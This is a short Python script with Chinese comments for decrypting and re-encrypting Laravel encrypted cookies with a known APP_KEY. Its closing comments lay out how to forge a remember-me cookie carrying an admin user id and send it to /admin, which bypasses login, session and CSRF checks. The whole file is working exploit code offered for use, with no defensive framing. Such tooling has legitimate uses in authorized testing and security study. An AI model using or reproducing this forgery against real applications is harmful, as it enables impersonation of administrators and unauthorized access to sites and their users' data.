# Laravel EncryptCookies / remember-me recaller 离线加解密与伪造
# 依赖: cryptography (AES-CBC)
import base64, json, hmac, hashlib, os, urllib.parse
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

KEY = base64.b64decode('<APP_KEY去掉base64:前缀>')  # 32B for AES-256-CBC

def decrypt(value, key=KEY):
    raw = urllib.parse.unquote(value.strip())
    p = json.loads(base64.b64decode(raw))
    iv = base64.b64decode(p['iv']); ct = base64.b64decode(p['value'])
    calc = hmac.new(key, (p['iv']+p['value']).encode(), hashlib.sha256).hexdigest()
    assert hmac.compare_digest(calc, p['mac']), 'MAC mismatch (wrong APP_KEY)'
    d = Cipher(algorithms.AES(key), modes.CBC(iv)).decryptor()
    pt = d.update(ct)+d.finalize()
    pad = pt[-1]; pt = pt[:-pad] if 1 <= pad <= 16 else pt
    return pt  # CookieValuePrefix + "id|remember_token|password_hash"

def encrypt(pt: bytes, key=KEY):
    iv = os.urandom(16)
    pad = 16-(len(pt)%16); data = pt + bytes([pad])*pad
    e = Cipher(algorithms.AES(key), modes.CBC(iv)).encryptor()
    ct = e.update(data)+e.finalize()
    vb = base64.b64encode(ct).decode(); ib = base64.b64encode(iv).decode()
    mac = hmac.new(key, (ib+vb).encode(), hashlib.sha256).hexdigest()
    j = json.dumps({"iv": ib, "value": vb, "mac": mac, "tag": ""}, separators=(',', ':'))
    return urllib.parse.quote(base64.b64encode(j.encode()).decode(), safe='')

# 前缀: CookieValuePrefix::create = hmac_sha1(cookieName+'v2', KEY).hexdigest()+'|'
# 伪造: plain = prefix + f"{admin_id}|{remember_token}|{any_nonempty_hash}"
# 发送: Cookie: <remember_cookie_name>=<encrypt(plain)>  (GET /admin 即可, 无需会话/CSRF)